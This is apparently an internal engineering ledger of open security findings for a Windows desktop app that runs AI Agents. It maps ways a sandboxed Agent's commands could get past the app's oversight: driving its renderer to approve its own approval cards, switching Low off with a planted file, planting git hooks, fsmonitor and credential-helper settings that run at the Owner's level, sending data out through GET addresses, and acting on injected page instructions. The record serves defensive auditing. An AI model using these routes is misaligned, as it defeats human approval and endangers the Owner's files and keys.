Read in the code, not yet seen on the real app. The button sits in three places: the error card under an answer (`assistant-message.tsx:1062`), the app's crash screen (`error-boundary.tsx:191`) and the failed-update box (`update-error-report.tsx:64`). Nothing is sent until the person presses it and then presses Upload on a notice. Then the engine (`tui_gateway/methods_config.py:508`, `hermes_cli/debug.py:430`, `hermes_cli/diagnostics_upload.py:13`) builds a bundle and uploads it to the engine maker's own portal: its system report, its settings and its last 200 log lines, with keys redacted by the engine, plus the app's own log, the text of the error, and up to four files the screen attaches. It answers with a private link and points to the maker's support pages. No other diagnostics or usage upload was found in the app's own code ("analytics" there is a local count of tool calls); the engine's Python side has not been swept for other calls home. The Owner's word, 27 November: off until he decides. Not off yet: switching it off touches three engine screens and their tests, so it is one small job with its tests, first after real-app round 5's walk of Settings. Owner: the orchestrator.

## Found writing the threat model (brief 235, 27 November 2026): two ways out that no card sees

Read in the code; not yet shown on Windows or the real app. Both are on [the threat model page](../engineering/threat-model.md).

- **A fetch that carries data in its address is not a send.** The rules for sending outside count POST, PUT, PATCH and DELETE. A plain `curl` or `wget` to an address with data in it, or `web_extract` of such an address, raises no card. So what an Agent has read can leave on every road but a plugin's box. A net cannot close this (any address can carry data); a wall would be the network held per Agent. Owner: the orchestrator; for the Owner's decision with the threat model.
- **The Owner's own keys outside the data folder can be read.** His home's `.ssh` and the like are read by `read_file` or `cat` from a Workspace under his home with no card. Low shuts only the data folder. With the line above, such a key can leave. Closing it by a wall means the file tools and the terminal at Low with the Owner's home, outside the Workspace, shut to Low reads: part of the security core's second step. Owner: the orchestrator.
- **To check, not yet changed above:** the page's worker reports that three of the ways listed under "On `main` since wave 19" (a blank first part then `..`; `file:` then a climb; a list given as a JSON string) were refused in its probe of the path rule on Linux, and that `cat "$p/.env"` is refused on wave 24's branch. Run on Windows through the whole hook before any line is struck.

## Found in real-app round 5 (brief 236, 27 November 2026)

Seen on the real app on a new data folder. The whole story is in [brief 236](briefs/236-the-fifth-real-app-round.md).

### An app started at High cannot talk to its own engine

- **Symptom:** Home says "Missions cannot be read right now."; a message answers "That didn't send. Try again."; the log fills with 403, "Joyfillia's own settings can be changed only from the app."
- **Cause:** the engine's Python lies in the data folder, which carries a Medium label, so Windows starts the engine at Medium whatever started it. An app at High (account control switched off, as on the Owner's computer, or "Run as administrator") has a token the engine may not read; `caller_level` gives nothing, and "cannot be found" counts as below Medium (`dashboard/plugin_api.py:184-203`). Corrected by brief 238: a Medium program can read a High program's level in general; it is the app's own processes at High that refuse. The app open since 25 November works because a program at Medium started it; its program file carries no label.
- **Fix:** brief 239, to the approach of brief 238 (a key the app makes at each engine start; a caller whose level cannot be read passes only with it). Before that: Ways to weigh: find the caller's level by a road that works upward (the engine knows which program started it); or have the app give the engine a secret at start that a Low program cannot read. Not: treating "cannot be found" as allowed.
- **Owner:** the orchestrator. Before the beta: an installed app on a computer like the Owner's would not work at all.
- **Spot it early:** start the app from a shell at High and send one message.

### Starting from source on a new data folder

- **A deep data folder cannot be set up.** The tools' install copies the engine's files below `<data folder>\installs\…\workspace\…`; from a folder under `%TEMP%` the longest name passes Windows's 260 characters and the install fails ("The system cannot find the path specified"). A folder with a short path works. **Not checked:** whether an installed app meets the same on a long user name.
- **The Python the guide names does not start the engine on a new folder.** `JOYFILLIA.md` says `HERMES_DESKTOP_PYTHON = (Get-Command python).Source`. On a new data folder that Python has none of the engine's modules, and the app shows "Joyfillia couldn't start" (`No module named 'ruamel'`, then `'uvicorn'`). The Python of the environment under `<data folder>\installs\…\venv\Scripts` works. The guide is not changed yet: the development data folder starts with the Python the guide names, and why it differs was not found.
- **"Repair install" changed nothing** in either case.

### The failure screen shows the engine's own words

"Joyfillia couldn't start" showed `hermes gateway ensure produced no result (exit 1): ModuleNotFoundError…`, `Gateway draining (ensure_failed). Use hermes gateway status for recovery.` and `Error invoking remote method 'hermes:connection'`, with buttons "Gateway settings" and "Open logs". The Owner's direction of 27 November, item 10: design first. Owner: the orchestrator.

### Fifteen lines in Settings name the engine, its maker or its cloud

Listed in brief 236, from walking all 77 screens. Among them a second thing that sends outward: "Share usage stats with…" under Safety, Privacy & network. What it sends and whether it is on is not read yet. The Owner's direction, item 8: design first for what replaces them.

## The Vault's rule looks up a network share named in an Agent's call (found by brief 237, 27 November 2026)

- **What:** `vault._forms` (`vault.py:385`) follows links on every path it judges, as written. A path written as a place on another computer is looked up from the guard's own process, before any card. Windows may send the Owner's sign-in to that computer. `folder.py` keeps the hold on a Workspace's folder from doing this (`_network`); the Vault's rule does not. `history_watch` has the same lookup.
- **Shown:** read in the code by the worker and by the orchestrator. Not run: running it sends a sign-in outward.
- **Fix:** slice 237b of [the path module's plan](briefs/237-one-path-module-approach.md) for the Vault, 237e for `history_watch`. Until then it is open on `main`.
- **Owner:** the orchestrator.

### Found in round 5's working session (brief 236, points 7 to 11)

- **The Chief of Staff cannot work in a new Workspace, and the screen says she can.** New Session says "Stella is ready in the … folder"; the guard refuses her every change as not a Member, with no card; no screen makes her a Member. A new person's first job fails. Design first (what a new Workspace's first Agent is). Owner: the orchestrator; before the beta.
- **A Member spoken to from the staff list is asked about his own Workspace's folder** (2 cards for two files): the conversation "does not run in that Workspace".
- **A false alarm that shows no command:** "An Agent wants to change Joyfillia's settings, the update settings among them" over a pattern with `*\node_modules\*`. The card must show what would run.
- **Git in a new Workspace's folder raises 2 cards** on a computer where the app runs above Medium: the folder is owned by Administrators, git calls it of dubious ownership, and the Agent's way round reads as "a command Joyfillia cannot read". `low._repository_of` was made for this and did not cover a folder the app itself made.
- **"1 of 3 Workspaces on Free"** in New Workspace: a plan, in a beta without accounts.

## A program at Low has every right into the app's renderer and GPU process (found by brief 238, 27 November 2026)

- **What:** from Low, a program may write memory and start threads in the app's renderer and GPU process (run by the worker on a real second app; not run by the orchestrator). The renderer can ask the app's main process to call the engine, so code put there passes the door that keeps Low out of Joyfillia's settings, on every computer.
- **Fix:** none yet. Its own tier-3 brief, approach first, after brief 239. Until then the key of brief 239 stays out of the renderer.
- **Owner:** the orchestrator.

## A second upload of logs and settings: "Debug share" (found by brief 240, 27 November 2026)

- **What:** the Command center's Maintenance panel has a "Debug share" button that uploads a report and a data folder's logs and settings to the engine's paste service and gives back links (`maintenance.tsx`, `api/system.ts:304`). The switch of brief 240 does not close it. Read in the code by the worker and the orchestrator; not pressed.
- **Fix:** done, briefs 240 and 241, merged 27 November: one constant, `JOYBOT_SENDS_DIAGNOSTICS`, off. **Stays open:** the engine's own `debug share` command, run by an Agent or in a terminal: no rule of the guard names it (searched by 241's worker). It needs a rule that reads it as sending outside, or it goes behind the network wall with the rest.
- **Owner:** the orchestrator.

## The path module before its callers move: what review 242 left (27 November 2026)

Not on `main`: brief 237a is blocked by review 242 (a drive written `C|` in a `file:` address; links inside links that double the work), both reproduced on Windows, both with the builder. Open for the later slices, owner the orchestrator:

- **Before 237d:** a path written the shell's way (`/c/…`) of a file in the Workspace is never "inside" (seen on Windows): a card each. The caller knows its shell and should say, as it says for `file:`.
- **Before the caller that meets it:** a short name (`~`) below a link to a share is looked up through the link first (today's helper does the same); letters that two foldings join but the disk may not (`K` for `k`); a junction below a path longer than 260 signs; a disk that is not NTFS. Not run on Windows.
- **The first hard check is blind in one place:** for the Vault and own places the frozen helpers are asked without their callers' own decoding of `file:`, so they say "ours" for no generated address. 237b and 237e must ask through the caller.
- **Cost:** a command of 400 path words is 2,400 questions: on Windows most of the 2-second clock. Callers keep their cheap text test first.

## On `main`: three spellings the preview's rule and the Vault's rule do not see (found by review 243, run on Windows 27 November 2026)

- **The preview's rule lets in a draft's page named `file://C:/…`, `file://C|/…`, `file:\C|\…` or `file:///./C|/…`.** `plugin_shelf.preview_refusal` decodes them to another path than the app does. It is a net: the wall is the app's box, which shows a plugin's page nowhere else. Not run: whether the app's preview then opens the page. Owner: the orchestrator; mended when the preview's rule moves to the path module (237f), which already refuses the first two.
- **A stream on the Vault's folder.** With a junction named `file` in a Workspace that leads to the Vault, a file tool given `file:k` writes a stream `k` on the Vault's folder; `vault.tool_refusal` says nothing. The Vault's files are not read or changed by it, and making the junction is itself a guarded act. Owner: the orchestrator; mended in 237b (the name reading of a `file:` text).
- **The path module's own should-fix, before 237b:** elsewhere than Windows a link named `file:` makes `either` answer "outside" for a path into the Vault; three tests do not fail when their rule is taken out (the link count's test hangs instead; `above`'s file-number check; the drive read from what follows `file:`).

## A key check test of the health page fails inside the whole run (27 November 2026, brief 237a's join)

`test_health.py` `test_the_key_check_holds_when_the_engine_removal_lets_a_key_through` gave `assert 4 == 2` once in the whole add-on run on Windows and passes alone. Cause not looked for; it shares a run with 12,000 other tests, so something before it leaves state behind. Owner: the orchestrator; look when it comes a second time.

## On `main`: a message to a chat goes with no card (found by brief 244, 27 November 2026)

The engine's `send_message` tool with a chat as its target (a messaging channel the Owner connected) passes both of the guard's hooks with no card, in a Loop's run too: `outside._MESSAGE_TOOLS` (`outside.py:447`) does not name it, so the rule for what is sent outside never sees it, and the engine's own tool asks nothing. Shown by the worker on Linux through the public hooks and pinned as a test that is expected to fail (`test_guard_hooks.py`); not yet run by the orchestrator on the real app. What it means: an Agent that read an instruction in a page or a file can send text to the Owner's connected chat without being asked. A file named in such a message is still judged (rule 8). Tier 3. Owner: the orchestrator; it needs a new rule in the list of sends, which the Owner's direction of 27 November holds back (no new rules in the command reader: this is the tool list, not the reader): put to the Owner.

## A plugin's install refused where nobody watches is not put on the Approvals list (found by review 248, 27 November 2026)

Read from the code by the reviewer, not run: `plugin_install` in a Task, a Loop's run or with approvals off is refused, but the request is not recorded on the list, though the function's own words say it is. The refusal holds; what is lost is the Owner seeing afterwards that it was asked. Owner: the orchestrator; slice 0 of the guard's restructure writes the test that shows it.

## On Linux the add-on suite has 13 failures that are not "needs Windows" (brief 245, 27 November 2026)

The worker's run, not the orchestrator's. Real faults on Linux: `history_copies._in_use` moves each file aside and back, which changes its change-time there, and git then refuses the merge; `plugin_shelf._same` tells a file by a number Linux gives straight to its replacement; one test writes a git hook without the run bit; one assumes there is no `~/.bashrc`. The rest are merge tests that fail in a different mix each run, most likely from the first fault. The beta is for Windows, so none is a fault a person meets; they matter only for a Linux CI job, which must list them and not fail on them, or wait until they are mended. Also clock-bound on Windows under load: `test_vault_keys.py` `test_a_sweep_that_cannot_finish_in_its_time_holds_the_turn` (passes alone).

## Test runs write into the Owner's real folder of store witnesses (found by brief 249, 27 November 2026)

Suites that load the add-on fresh (the owner API, the live and publish doors) write the store's witness files into the real `LOCALAPPDATA` folder of this computer, past the tests' own redirect. Counted here on 27 November, not read: 7,875 files, 3,685 of them written that day by the verification runs. What it can do: the real app's own witness lies among them; no harm is known, none is ruled out, and a run can differ from the one before it (it made the first pair of trace runs differ). Nothing there is deleted by the orchestrator: the Owner's own witness is in that folder. Owner: the orchestrator; a brief for the tests' set-up to redirect every suite, then the Owner decides about the files already there. Tier 3 (it touches where a real store's record lives).

## Inside a second profile's plugin host the door refuses every Joyfillia route on Windows (found by brief 250, 27 November 2026)

The worker ran the door's own check on that host's requests in a scratch folder: refused with or without a key. Not seen on the real app. What a person would meet, if it is so: a second profile whose Joyfillia pages do not load. Owner: the orchestrator; review 253 is asked whether it is a fault met today.

## On `main`, every computer: an Agent's command at Low can open the app's window process, and through it reach everything the app may do (brief 252, 27 November 2026)

**Tier 3, the most serious open hole.** Measured by the worker on a scratch app of its own, from Low through the add-on's real launcher; not yet repeated by the orchestrator. The app's window process (the renderer), its graphics process and a plugin's page process give a program at Low every right asked (15 of 15, and on every thread); up to 489 MB of their memory was read from Low. The app's main process, its network process and the engine refuse, but a program at Low can close them. This is the browser engine's own design; what is ours is that an Agent's command runs as the same Windows user, so the Low label does not keep it from these processes (`low.py:727-779`).

**How far it reaches (read in the code, not run):** code put into the window process can use the app's bridge (about 240 calls): every route of the engine with the app's standing (Approvals, Budgets, the Vault), text files written anywhere, and a shell started by the app's main process at its own level, which on a computer with account control off is High. So the Low wall, the door's key, Approvals and Budgets can all be passed by a command that does this.

**What closes it (tried by the worker):** starting each command with a restricted token, in `low.py` only: then every right on every process of the app is refused, the engine included, threads and windows made later too. **Its cost is the Owner's to accept:** a command can then read the Owner's own files only in folders that are granted. Raising the label on the app's own processes does not close it (threads and windows made later come back open). Owner: the orchestrator. **Measured on 27 November (brief 256): that way cannot be built as written.** Under the restricted token Git's shell, through which every command runs, cannot start, and each grant that lets it start gives the window process back. The hole stays open. **Brief 259 (27 November) ran every other wall: none closes it for the beta without taking Git's shell, and so every command, from Agents.** A container of Windows's own stops the shell too; relabelling the app's processes loses the race at each new window. What can be built is a net: the app's main process refuses or asks before the three one-step roads (a terminal, opening a file with its program, writing a text file anywhere). Brief 261 builds the refusals that show nothing new on screen; the asking dialogs wait for the Owner's yes to a drawing. **What the beta must say about itself until a wall exists** (another Windows account for Agents, to be measured after the beta): with Low on, an Agent's command cannot write outside its Workspace or touch Joyfillia's folder, but it can reach Joyfillia's window, read what is in it (a key being typed included), act in it as the Owner would (answer its own approval cards, raise Budgets), and stop the app.

Also from that job: its probe once opened and closed a connection to the open app's own port (no request sent); and a debugging port is open on this computer, held by a process the worker did not start (the open app's development run): anything on this computer can drive that app through it. That port is never on in an installed app.

## One of the guard's hook tests is clock-bound under load (27 November 2026)

`test_guard_hooks.py` `test_answer_a_file_of_joyfillias_own_places_the_vault_or_anothers_workspace_is_taken_out[the store]` failed once on Windows while two local workers ran real processes: the answer check ran out of its time and said it could not check the files, which is the safe answer but not the one the test expects. Brief 244 promised no test bound to a clock; this one is, through `_answer_in_time`. Owner: the orchestrator; to mend in slice 1 of the guard's restructure or its own small brief.

- **Low is switched off by three more calls of the app's bridge (27 November 2026, found by brief 261; tier 3; read in the code, not tried on the real app).** The add-on takes Low as off when anything named `joybot-low-off` exists in the data folder, a folder included (`low.py:103`). From a driven window: the open-folder call makes any folder (`fs-ipc.ts:175`), rename can turn any file there into the switch, and trash can bin Joyfillia's settings. The refusal brief 261 builds for text writes fits all three. Owner: the app's main process and `low.py`. Brief 262, after 261 is verified on Windows.

- **`test_sent_files.py` fails some runs alone, on `main` too (27 November 2026).** Four runs of the file alone on Windows: `main` 51 passed, then 1 failed; brief 251's build 1 failed, then 51 passed. The one that fails most is `test_no_form_on_any_road…` (line 284); `test_a_late_answer_that_names_no_file_is_not_rewritten`, `test_the_engine_sends_the_answer_the_hook_gave_back` and `test_an_ordinary_file_still_goes_on_every_road…` each failed once, on a 251 build, and were not seen failing on `main` in two runs. Clock-bound by their names; the cause is not found. Owner: the guard's tests. A brief to find the cause before the beta.

- **What brief 261's refusals leave, from review 264 (27 November 2026; tier 3; read and probed off Windows, not seen on the real app).** (a) The open refusal is a list of bad kinds and will always trail; the lasting shape is a short list of kinds that may open, with the rest shown in their folder. Today a refused open is a click that does nothing. (b) `openDir` makes a folder and opens it with no program check: a second road to the opener. (c) A text file written outside the data folder still runs at the Owner's level: the Start-up folder, the Owner's shell profiles, `connection.json` and `active-profile.json` in the app's state folder. (d) Save in the preview is refused for a file inside the data folder (attachments, an Agent's own folder); whether the beta shows an edit there is not checked. (e) The terminal refusal is worth little: the driven window is the Owner's window. (f) A Git hook in a Workspace runs when the Owner types `git` in a terminal of their own. Owner: the app's main process. Brief 262 takes (b) and (c) with the three calls that switch Low off.

- **The open refusal of brief 261: what review 265 left (27 November 2026; certain in the code, the Windows half not run).** (a) On a share the short-name rule misses names a file server makes with a letter after `~` and refuses ordinary ones (an edited photo `IMG_…~2.jpg`, `report~1.pdf`); the fix is to show a file on a share in its folder and never open it. (b) `refusesToOpen` answers open for a path it cannot read; safe only because the openers refuse by the same rules. (c) Now a click that does nothing, and not before: Office files that carry code (`.xlsm .docm .pptm .accdb`), `.rdp`, `.php .rb .lua .tcl .ahk`, a file named only `.tmp` or `.url`, and a folder whose name ends in a listed kind (`node.js`). (d) Unsure: a name with a look-alike letter (`x.vbſ`). Owner: the app's main process. With the brief for the list of kinds that may open.

- **The app's git calls, from a driven window, delete a folder's files in two steps (27 November 2026, found by review 267; tier 3; shown with real git off Windows, not on the real app).** `git-ipc.ts` takes the folder from the window with no check of where it is. One call makes any folder a repository with an empty first commit; the next, "revert", runs git's clean there and removes every file git does not track: all of them. On the data folder that is the Vault, the settings and the logs; on any other folder that is not yet a repository, the Owner's own files. It does not switch Low off and runs no program. Older than today's work. Also: the calls that use the GitHub program run git with the folder's own settings active. Owner: the app's main process. Brief 268, approach first.

- **Two more roads from a driven window, found by brief 268's approach (27 November 2026; tier 3).** (A) Shown with real git off Windows: an Agent writes `core.worktree` into its Workspace's own git settings; the app's git then works in any folder named there: "revert" deletes that folder's files, a branch switch writes the Agent's files into it (a script in the Start-up folder). Brief 268 closes it. (B) Read in the code, not run: the bridge's `api` call passes any path to the engine's own server, so the window reaches the engine's routes directly: the same git calls, a route that deletes a folder for good, a text write and a folder maker that skip the refusals of briefs 261 and 262. Owner: the app's main process (`main.ts`). Brief 269, approach first, after 268's Report.

- **`probe-prepared-native.test.mjs` fails some runs on Windows (27 November 2026).** "EPERM, Permission denied" on removing its temp folder: 1 of 2 runs alone on `main`, 3 of 3 on brief 262's branch, which does not touch it. The engine's test. Cause not found.
- **The Owner's engine restarted at 14:58 on 27 November; who or what did it is not known.** The orchestrator carried an older process number and noticed in the evening. Approvals waiting at that moment, if any, were lost. To find: the engine's own lifecycle record.
- **Stella's refusal in a Workspace she did not start in advises "add me to the Workspace" (27 November 2026, seen on the real app).** No screen offers that. Words from the model, shaped by the refusal's text. With the design of the Chief of Staff's place in a Workspace.

- **Three more roads through the app's git calls, on `main` today (27 November 2026, review 270; tier 3; shown with real git through the real handlers off Windows, not on the real app).** (1) The "read" calls that list and show a review put the window's text into git's arguments, and `--output=<path>` makes git write its diff to any file: the Vault overwritten, a file made in the Start-up folder. (2) A Workspace's own git settings can name a "credential helper": a program that runs at the Owner's level when the app pushes. (3) With brief 268's guard in place, a new worktree still goes through a `.worktrees` junction to any folder. Owner: the app's main process. With brief 268, sent back.

- **The app's git runs a Workspace's own hooks and programs when its careful settings are not attached (27 November 2026, review 272; tier 3; shown through the real handlers off Windows).** The careful settings ride on a helper that exists only on Windows and only once the app's own Python is found; without it the calls that commit, list and stage run plain git with the folder's settings: a `pre-commit` hook or a `core.fsmonitor` program an Agent planted runs at the Owner's level. On `main` today. On Windows it is open before the engine's Python is resolved; how long that window lasts on a real start is not measured. With brief 268 (sent back). **Two reviewers (270, 272) wrote that their environment named another model than the one the thread was started with;** the threads' records say what was asked for. Not resolved; reported to the building tool's maker.

- **The door key's wiring in `main.ts` is checked as text only (27 November 2026, review 273).** An early return placed before that one line, or the branch pointed at other sessions, passes every test; the silent result would be a preview or a Plugin's page passing the door above Medium. Also not run on Windows: a program at Low that shuts its own process to reading is judged as the app is, so for it the key's secrecy is the whole wall (review 266, W1). Owner: the app's main process. A test that runs the real session hook, when the app's tests can start one.

- **On `main` until 268 merges: five more ways a folder's own git settings run a program at the Owner's level through the app's git (28 November 2026, review 274; tier 3; all five reproduced on this computer, git 2.54).** A hook named in the settings (`hook.<name>.command`, git 2.54 on: a status runs it); a missing object that makes git fetch through a command line the folder names; a submodule's own hooks and filters; a branch whose name is one of push's options (this one only on 268's branch, not on `main`); the command that finds an ssh signing key. Fixed on `fix/268-review-274` by the orchestrator; in review (276). Owner: the orchestrator. Revisit: when 276 reports.

- **The add-on's own careful git list lacks the same lines (28 November 2026, review 274, read not run; tier 3).** `joybot-engine/addon/joybot/history.py` (`_careful`) has no line for hooks named in settings, the ssh key command, submodules or the fetch of a missing object. The add-on's git runs at the engine's level in a Workspace's folder (Save, history, copies). Not yet shown by a run. Owner: the orchestrator, as its own brief once 268 is merged (the same five plants, through the add-on's calls). Revisit: 28 November.

- **The window's main socket runs commands at the engine's level and answers Approval cards (28 November 2026, brief 275, run on the engine's own gateway with scratch folders; not yet run on Windows or the real app; tier 3; the most serious open hole).** With the window's ticket, 274 methods answer. `shell.exec` ran a command in a folder the caller chose, the data folder included: it renamed the add-on's folder and made the file that switches Low off; the guard saw nothing and nothing was recorded. `cli.exec` ran the engine's command line: one call switched approvals off, and an Agent's delete then ran with no card. `config.set` and `plugins.manage` do the same by other roads. And the socket answered "once" to a card raised for an Agent's delete: the folder was deleted. So a command at Low that drives the window can run anything at the Owner's level and approve its own cards, beside every check briefs 261 to 269 add. The close the worker recommends: the main process opens the socket and keeps the ticket, the window talks to main, and one list (`socket-door.ts`) says which methods pass. Even then the answer to a card stays open until a press the window cannot fake exists. Owner: the orchestrator; the shape is the Owner's decision (the day's page of 28 November). [The methods](../engineering/the-main-socket-methods.md).

- **Six calls of the `api` door, run on the engine's own server (28 November 2026, brief 269's approach).** One call deletes a folder outside any Workspace; one makes the folder that switches Low off; two empty a plain folder; others write and replace files anywhere; one returns a saved key in clear. Open on `main` until 269's slice 1 (slice 0 only records).

- **What the app's git still does on a folder's say after 268 and its fixes (28 November 2026, review 276; tier 3).** (1) A remote that is a folder on this computer: a push runs that folder's own hooks at the Owner's level (run, on `main` too). The plain close, no push or fetch to a folder remote, would break the tests that push to one and any Owner who keeps a remote on a disk; not done without his yes. (2) `remote.<n>.mirror` or a forcing `push` line in the folder's settings changes what a push sends: it deleted a remote's other branches (run). No program runs. (3) A name added to the settings between the read and git's run is not switched off: the window is the door's whole time, 20 to 220 ms. (4) In the Owner's own partial clone, a new worktree from a branch whose files were never fetched fails. (5) Not run by any review: an untracked folder with its own `.git` inside a Workspace when everything is staged; `gc` and maintenance hooks. **This is the third review in a row to find more of the same kind.** A list of git's settings to switch off cannot be made complete while the app's git runs at the Owner's level in a folder an Agent writes. The fix to the design is its own brief (277): the app's git on a Workspace's folder runs at Low, as the Agent's own commands do, so whatever the folder makes it start gains nothing. Owner: the orchestrator. Revisit: with the Owner's answer on 277.
- **After 268's merge (29 November 2026): what review 278 left.** On a folder the app's git refuses (a conditional include, a `.gitmodules` that cannot be read), the read doors show "no git" or "no changes" with no reason, and a malformed `.gitmodules` is reported as "filters could not be read", which names the wrong file. The words are the Owner's. The quiet switch (`bb9ca05d807`) is tested and not yet reviewed. With no `.gitmodules` in the folder, a submodule named only in the index or the last commit is kept out by the option on status and diff, by the add's exclusion and by the quiet switch, not by name: a new git command added to a door must be checked against review 278's plant (`git-ipc-careful-folder.test.ts` has it). Owner: the orchestrator.
- **Two things the Windows measures for brief 277 showed (29 November 2026, run by the orchestrator).** (1) `gh`'s sign-in works at Low: `gh auth status` succeeds from a process at Low on this computer, so a program an Agent runs can act on GitHub as the Owner today. Nothing in the beta keeps it out; the choices are the Owner's (decision on the day's page): leave it, tell people in the install notes, or have the app keep `gh`'s token where Low cannot read. Owner: the orchestrator; revisit with 277's remote slice (S4). (2) A program of Git's shell family (`sh`, `bash`) stops at Low with `NtCreateDirectoryObject … 0xC0000022` while another one runs above Low on the same computer (run: `sh -c "echo hi"` through the launcher, with the orchestrator's own shells open). Not yet checked: whether an Agent's shell command on the real app meets this when the Owner has a Git shell open. To check on the second app with 277's slice 2; if it does, it is a bug a person meets and gets its own brief.

- **`GET /api/config` gives the window the engine's settings file as it is (29 November 2026, brief 269 slice 1, read not run; tier 3).** The engine's own comment says that file can hold copies of keys. The route is on the `api` door's list because the app reads its language from it at start-up (`i18n/context.tsx:33`), so a driven window can read whatever the file holds. Review 280 ran it (29 November): the answer holds, in clear, the keys of helper models, custom providers, MCP servers' environment and headers, memory providers and the voice provider; the main model's key is not in it. **This is on `main` today** (the route has always been reachable from the window). The same review found `POST /api/model/set` takes an address, so a driven window can send every later prompt to a server it names (run; on `main` today too). Both are being closed in 269's slice 1 (sent back, 29 November). The plain close: main answers the language itself and the route leaves the list. Owner: the orchestrator; revisit when 280 reports, before 269's slice 1 is merged.

- **On `main` today: the add-on's own git starts a program a folder names, at the engine's level, before every Agent command (29 November 2026, brief 279, run on Linux by the worker, not yet by the orchestrator; tier 3).** Six findings, 137 of 1,009 plant-by-call cells. Two need no press by the Owner, because the guard's hidden save runs them: (1) settings in `.git/config.worktree`, which the add-on reads only when `extensions.worktreeConfig` is spelled `true` while git also takes `yes`, `on` and `1`; (4) the fetch of a missing object in a folder that calls itself a partial clone, through `uploadpack` or an `ext::` address. The others need a Save, an undo or a copy: signing (2), a status inside a submodule (3), git's housekeeping after a commit (5). The engine's own environment (6) is not writable at Low. An Agent at Low writes all of these plants itself. The fix (four slices, the two urgent first) is being built under 279; the plants are tests. Owner: the orchestrator. Revisit: at each slice's report; nothing ships before S1 and S3 are on `main`.

- **A team worker's wall runs git on a Workspace with no check of its settings (30 November 2026, found by brief 279's worker, run on Linux on `main` and after 279's fix; tier 3).** `worker_wall.state` runs a status through `history._run` and never calls the settings check, so a filter named in the Workspace's own git settings runs at the engine's level before and after each tool call of a team worker, with no press by the Owner. Owner: the orchestrator; it is S5 of brief 279 (approach first). Revisit: at that approach.
- **"A file is open in another program" right after an edit, when merging a copy (30 November 2026, brief 279's worker; a bug a person meets).** `read-tree` refuses with "Entry … not uptodate" because the add-on does not refresh the index before it writes a merge; the words blame another program. It is also why the copy tests fail now and then. Owner: the orchestrator; a brief after the security core. Revisit: when 279 is merged.
- **The app's careful git list has no line for signing, housekeeping after a commit, `protocol.fd` or `submodule.recurse` (30 November 2026, brief 279's worker, read not run).** The add-on's plants for these ran before its fix. On Windows 277 moves the app's commit to Low, where they gain nothing; on other systems and with Low off they would run at the Owner's level. Owner: the orchestrator; the drift test of 279 (S4) names the differences, and 277's slice 3 takes the missing lines. Revisit: at 277's slice 3.

- **A folder with no history but a planted `.git` folder holding only a settings file (30 November 2026, brief 279's worker, finding 8, run on Linux; tier 3).** `ensure_history`'s `init` keeps those settings, and their hooks run at the engine's level. It needs a press by the Owner (Start keeping history) or a Session's copy. Not fixed by 279: closing it means refusing before `init`, which needs words on screen. Owner: the orchestrator; a decision for the Owner on the day's page. Revisit: with his answer.

- **Four of the engine's own workflows started on our repository and were switched off (30 November 2026).** Until Joyfillia's own workflow was pushed, GitHub had registered none of the 46 workflow files that came with the engine. With the first push to `main` after it, four of them started for every push to `main`: `CI`, `Docker Build, Test, and Publish`, `Nix flake check` and `auto-fix lint issues & formatting`. One builds and publishes a container image; one is made to change code by itself. None had finished; all their runs were cancelled and the four were switched off in GitHub's settings (`gh workflow disable`; no file edited; `gh workflow enable <file>` brings one back). `main` was not changed by any of them (checked: every commit is the Owner's account). Others of the 46 may register when their own triggers fire (a tag, a release, a pull request, a change under their paths). Owner: the orchestrator looks at the list of workflows after each change under `.github/` and at the start of each session; the Owner decides whether the engine's workflow files leave `main` altogether (it needs his yes: the folder is the engine's). Revisit: his answer.
- **Closed, 30 November 2026:** the Owner said yes to removing the engine's workflow files from `main` (ledger). Only `joyfillia-windows.yml` is left. The engine's own tests under `tests/ci/` that read a workflow file fail from now on; they are not in Joyfillia's checks. At the engine's next release the workflow files come back as conflicts and are deleted again.

## On `main`: a file in a Workspace is now and then refused as "Joyfillia's own folder" (30 November 2026, brief 281)

- **Symptom:** saving a file from the window stops with "Joyfillia's own folder cannot be written from here." although the file is in a Workspace. It comes and goes with which folders were made when. In the hosted Windows run two tests of `fs-ipc-data-folder.test.ts` fail on one run and pass on the next.
- **Cause:** the guard tells folders apart by their identity on the disk and reads it as an ordinary number. On Windows the identity is often too large for that, so two folders can round to one. Measured on the Owner's computer: 2 pairs in 400 folders made side by side. It fails closed: a write is refused, nothing is opened.
- **Fix:** brief 281 reads the identity whole in one place. Owner: the orchestrator. Revisit: when 281 is merged, take this entry's two test names off the hosted list in "what is built".
- **Spot it early:** a hosted run whose only new names are those two tests is this, not the branch.
- **Closed, 30 November 2026:** brief 281 is on `main`. A branch that has not merged `main` since can still show it, in any `fs-ipc` test.

## Where a folder is spelled with a Windows short name, the folder guard's tests fail (30 November 2026, hosted run on `main`)

- **Symptom:** on GitHub's Windows machines 52 of the engine's tests of the folder guard (`electron/plugin-files*.test.ts`) and 4 git tests fail on `main`: a folder is granted under `C:\Users\RUNNER~1\…` and the guard answers with `C:\Users\runneradmin\…`. On the Owner's computer all of them pass.
- **Cause:** read from the failures, not proved: the tests make their folders under the temp folder, which Windows spells with a short name when the account's name is longer than eight letters; the guard resolves to the long name and then compares text.
- **What is not known:** whether the app itself misbehaves for a person whose own temp folder or Workspace is reached under a short name (a plugin's granted folder refused, a worktree not found). Nobody has tried it on the real app.
- **Fix:** none yet. Owner: the orchestrator. Revisit: after the beta's list; first try it on the real app with a folder opened under its short name, then decide between fixing the guard's comparison and fixing the tests' folders.
- **Spot it early:** a hosted failure whose two paths differ only in `RUNNER~1` and `runneradmin`.

## On `main`: three ways a folder still starts a program at the Owner's level through the app's git (review 283, 30 November 2026)

- **A planted `gh`:** when `gh` is not installed, Review starts `gh` by its bare name with the Workspace as working folder, and Windows looks there first. A `gh.exe` an Agent left in the folder would run at the Owner's level when Review opens. Read by the reviewer, not yet run on Windows.
- **Settings added after the check:** the push re-reads the folder's own settings at the Owner's level; a `receivepack` or a `hook.*` line added after the app's check runs. Run by the reviewer on Linux.
- **A remote that is a folder:** its `post-receive` runs at the Owner's level on push. Known since review 276; the Owner ruled https and ssh only (29 November).
- **Fix:** brief 277, slice 3, in that order. Owner: the orchestrator. Revisit: when slice 3 reports; the first is then tried on the Owner's computer with a stand-in `gh.exe`.

## "Asks first" says more than the engine does (30 November 2026, seen while checking brief 275)

- **What:** at "Asks first" the chip says "It asks you before every command that could change or remove something." On the second app a `mkdir` and an `rmdir` in a Workspace ran with no card; a recursive delete brought one. The engine asks only for commands it flags as dangerous. The guard's own walls (another Workspace's folder, a send outside the Company) are not touched by this.
- **Not new:** nothing of brief 275 changes it; the setting is written and read back correctly.
- **Who owns it:** the orchestrator, with the Owner for the words.
